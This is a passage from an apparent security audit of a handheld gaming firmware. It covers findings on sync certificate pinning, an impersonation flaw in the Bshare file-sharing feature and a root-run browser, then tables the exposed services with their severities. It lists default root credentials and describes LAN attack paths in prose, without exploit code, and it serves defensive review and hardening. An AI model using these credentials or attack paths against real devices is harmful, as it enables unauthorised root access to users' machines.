     and RomM has `/api/heartbeat`. Stop if the answer doesn't match `c.serverName` (store the ID at pairing).
  3. With `https` and `homesync_tls = off`, pin the certificate's SHA-256 at pairing (as `remote_ftp.cpp`'s `sslContext`
     does), instead of accepting any.
- Verify: host test with two stand-in servers. Pair against A on "network 1" (fake gateway MAC via an env override such as
  `BANANA_SYNC_NETID`). With the ID changed to "network 2" and server B at the same URL, `banana-sync sync --auto wifi`
  sends no request (check with B's access log). `banana-sync sync` (manual) still asks.
- Needs hardware: no

### NET-09: Bshare sends to whichever address last claimed a peer's fingerprint, never checking the peer's certificate against it
- Severity: low
- Location: ui/src/bshare.cpp:306-321 (`notePeer`), :932-947 (`curlFor`), :975-990 (`send` reads `bshare-peers`)
- Problem: `notePeer` stores any announcement under its claimed `fingerprint`, from multicast or `/register`, unauthenticated,
  so the last announcement wins. The fingerprints of nearby phones are public because they announce them. An attacker
  re-announces a phone's fingerprint and alias with its own IP and `"protocol":"http"`. When the owner then sends files to
  "their phone", the files go to the attacker, in clear. For `https` peers, LocalSend's fingerprint is the SHA-256 of the
  peer's certificate, but `curlFor` turns verification off and never compares the certificate with the fingerprint.
- Fix: in `notePeer`, don't let a new address take over a known fingerprint seen less than 600 s ago from another address,
  unless the old one stopped answering `/info`. For `https` peers, check the certificate in `curlFor`: set
  `CURLOPT_SSL_CTX_FUNCTION` with a verify callback that hashes the leaf (`X509_digest(..., EVP_sha256())`, uppercase hex)
  and accepts only if it equals the peer's `fingerprint`, as `remote_ftp.cpp`'s pinning does. In the send UI, mark `http`
  peers as "not verified".
- Verify: a host test announces fingerprint F from 127.0.0.2 with `protocol:http` after F was seen from 127.0.0.3. `send F`
  still targets 127.0.0.3. An `https` stand-in whose certificate doesn't hash to F is refused.
- Needs hardware: no

### NET-10: The web browser (WPE WebKit through Cog) runs as root with no WebKit sandbox
- Severity: low (hardening; on demand only)
- Location: system/rootfs/usr/libexec/banana/run-browser (whole file); buildroot/configs/banana_thor_defconfig (`BR2_PACKAGE_WPEWEBKIT=y`,
  no `BR2_PACKAGE_WPEWEBKIT_SANDBOX`)
- Problem: the menu runs as root, and `run-browser` runs `cog` as root with `HOME=/data/browser`. WPE's web-process
  sandbox (bubblewrap) is not enabled. On café or school Wi-Fi, the network controls every `http://` page and captive
  portal, so any WebKit renderer bug becomes root with the card mounted. This is not a bug in the code, but it is the
  largest remaining client-side surface on the network.
- Fix: enable `BR2_PACKAGE_WPEWEBKIT_SANDBOX=y` (it pulls bubblewrap and libseccomp). Run Cog as an unprivileged user:
  `chown -R browser /data/browser` is impossible on exFAT, so mount a per-user tmpfs or an ext4 image, or run with
  `setpriv --reuid=nobody --regid=nogroup --clear-groups` and the cache in `/run/browser`. Keep the start page `file://`
  (no remote default).
- Verify: open the browser, then `ps -o user,comm | grep -i web` shows the WebKit processes as non-root. A test page
  (`https://webkit.org/`) still renders.
- Needs hardware: yes

---

## Every service and outbound fetch

Port numbers are TCP unless noted. "Default" means a fresh card on the Thor.

| Service | Image | Port | Default | Auth | Worst case from the LAN | Finding |
|---|---|---|---|---|---|---|
| USB debugging SSH (dropbear `-B`) | Buildroot | 22 on 10.55.0.1 | **on** (HW_USB_DEBUG=yes) | none (blank root password) | root shell from Wi-Fi via a host route | **NET-01**, SYS-02 |
| USB debugging serial getty, adbd, udhcpd | Buildroot | USB only (ttyGS0, FunctionFS), udhcpd UDP 67 on usb0 | on | none | root, with the cable only | SYS-02 |
| USB debugging via ROCKNIX usbgadget + sshd | ROCKNIX | 22 (all interfaces) | on, but sshd only if SSH is enabled | root password `rocknix` | root shell | NET-03, SYS-02 |
| SSH (dropbear `-s`) | Buildroot | 22 (all) | off | public keys only | root, for whoever can write `authorized_keys` over SMB | SYS-09 |
| SSH (ROCKNIX OpenSSH via `ssh up`) | ROCKNIX | 22 (all) | off | password `rocknix` or keys | root shell | **NET-03** |
| File sharing (ksmbd) | Buildroot | 445 | off | `banana`/`linux` (public) or Guest | root code execution (ports, updates, keys...) | **NET-05**, **NET-06**, SYS-09, AUX-03 |
| File sharing (ROCKNIX Samba: smbd, nmbd, wsdd2) | ROCKNIX | 445, 139, UDP 137/138, WS-Discovery 3702 | off (on in `OS_BUILD=community` builds) | none (guest = root), whatever the menu says | root at next boot (`.config/autostart`, `.update`) | **NET-02** |
| Avahi mDNS | ROCKNIX | UDP 5353 | off (`avahi.conf` service flag; smbd `Wants=` it) | none | discovery and name leak only | not a finding |
| Bshare (LocalSend server and multicast) | both | 53317, UDP 53317 multicast 224.0.0.167 | off (on while the app is open, or Receive "Ask"/"Quick save") | optional 4-digit PIN | crash (LIB-01); `.sh` into Ports; `.so` drop for NET-04 | LIB-01, LIB-11, **NET-07** |
| Bshare send (client) | both | out to the peer's port | on demand | none (no certificate check) | files to an impostor | **NET-09** |
| RetroArch network commands | ROCKNIX | UDP 55355 (all interfaces) | **on during every RetroArch game** (dual-screen) | none | quit, states and memory, screen capture, `LOAD_CORE` dlopen as root | **NET-04** |
| RetroArch network commands | Buildroot | (none: stdin) | n/a | n/a | n/a | not a finding |
| Syncthing GUI and sync | ROCKNIX | 8384 (GUI on 0.0.0.0), 22000, UDP 21027 | off (`syncthing.enabled=0`; no menu row) | `root`/`rocknix` | files, and a GUI as root | not reached from Banana's menu |
| simple-http-server (`-u` upload, `/storage`) | ROCKNIX | 80 | off (`simplehttp.enabled=0`; no menu row) | `root`/`rocknix` | read and write `/storage` (= NET-02) | not reached from Banana's menu |
| ttyd, Tailscale, ZeroTier, WireGuard | ROCKNIX | (add-ons, or off) | off | own | n/a | not checked further |
| Updater (check and download) | Buildroot | out: api.github.com, github.com, bananaos-cfw.dev | check on demand (daily opt-in) | HTTPS; beta Basic auth | a planted `.check` or `.beta` installs an attacker image | **NET-05**, SYS-08 |
| Updater | ROCKNIX | `/storage/.update` tars (HW_UPDATE=local) | n/a | md5 inside the tar | flashed at boot by anyone who can write `[update]` | NET-02 |
| Home server sync (banana-sync) | both | out: the paired URL (often `http://` on the LAN) | off (auto sync opt-in) | Bearer token | token theft; files planted or deleted | **NET-08**, LIB-05, LIB-10 |
| Store, catalog and app downloads | both | out: GitHub | on demand | HTTPS + checksum | code as root via catalog/app.json | EXT-02, EXT-03 |
| Files' servers (banana-fetch: SMB, SFTP, FTP/FTPS) | both (no SMB on ROCKNIX) | out | on demand | user's; SFTP host key and FTPS cert pinned on first use | session crash (LIB-02) | LIB-02 |
| Steam (DepotDownloader) | both | out: Steam, GitHub | on demand | Steam | token theft over SMB | AUX-03 |
| NTP (`ntpd -q -p pool.ntp.org`) | Buildroot | out UDP 123 | at every Wi-Fi connect | none | wrong clock (TLS validity window, daily-check gating) | not a finding (low) |
| Wi-Fi "test" (`http://bananaos-cfw.dev/`, `http://github.com/`) | Buildroot | out | on demand | none | none (reachability only) | not a finding |
| Web browser (WPE/Cog) | Buildroot | out | on demand | TLS | renderer bug -> root | **NET-10** |
| PPSSPP remote ISO and web debugger, Dolphin, Azahar | Buildroot | (none at the shipped configs) | off | n/a | n/a | not a finding |

## Summary

| ID | Severity | Title |
|---|---|---|
| NET-01 | critical | Buildroot Thor: USB debugging's passwordless root SSH (10.55.0.1) is reachable from Wi-Fi (weak host model), on by default |
| NET-02 | critical | ROCKNIX: File sharing On = guest-as-root Samba over `/storage/.config` and `/storage/.update`: root at next boot; the menu claims a password |
| NET-03 | high | ROCKNIX: SSH On = OpenSSH root with password `rocknix` on Wi-Fi; the menu says keys only; the switch needs a restart |
| NET-04 | high | ROCKNIX: RetroArch's UDP 55355 command port open to the LAN during every game (quit, states, memory, `LOAD_CORE`) |
| NET-05 | high | Buildroot updater takes download URLs from the SMB-writable `.check` and runs `.beta` as a curl config |
| NET-06 | high | Buildroot share's public default login (`banana`/`linux`) + read-write `/data` as root = LAN root; needs a per-device password |
| NET-07 | medium | Bshare files `.sh` into the Ports shelf (no prompt in Quick save); 4-digit PIN brute-forceable; request/peer-table injection |
| NET-08 | medium | Home server auto-sync sends the Bearer token in clear to whoever holds the paired LAN address on any network |
| NET-09 | low | Bshare send trusts the latest claimant of a fingerprint and never checks the peer certificate |
| NET-10 | low | The web browser runs as root with no WebKit sandbox |

## Not checked
- None of these were run on a real Thor. NET-01 was reproduced with Linux network namespaces on the review host (veth
  `usb0` with no carrier). Everything ROCKNIX-side was read from ROCKNIX's sources at the pin, not observed on a running image.
- Whether ROCKNIX's release or nightly builds that users sideload onto set `OS_BUILD=community`, which turns Samba and SSH on by
  default (`rocknix/package.mk:84-88`). At the pin, nothing in ROCKNIX's tree or its CI sets `OS_BUILD`, so the Banana image
  build (`make docker-SM8550`) gets both off.
- Whether Buildroot's `adbd` (android-tools) also listens on TCP 5555 when `service.adb.tcp.port`-like properties are absent.
  I assumed USB-only.
- The exact curl config options that turn `.beta` into a file exfiltration (`upload-file`/`url` combinations). The
  proxy-and-insecure path in NET-05 is enough on its own.
- ksmbd-tools' exact keyword for SMB3 encryption in the shipped version (NET-06's optional hardening).
- ROCKNIX's `wsdd2` and `avahi-daemon` start conditions in detail, and the add-on services (ttyd, Tailscale, ZeroTier),
  which Banana's menu has no rows for.
- IPv6: neither image's services were checked for IPv6-only exposure (for example dropbear on `::` for `ssh up`). The
  Thor kernel has `CONFIG_IPV6=y`.
- Bluetooth (not LAN), and the RetroAchievements and scraping clients beyond the LIB-10/LIB-13 findings.
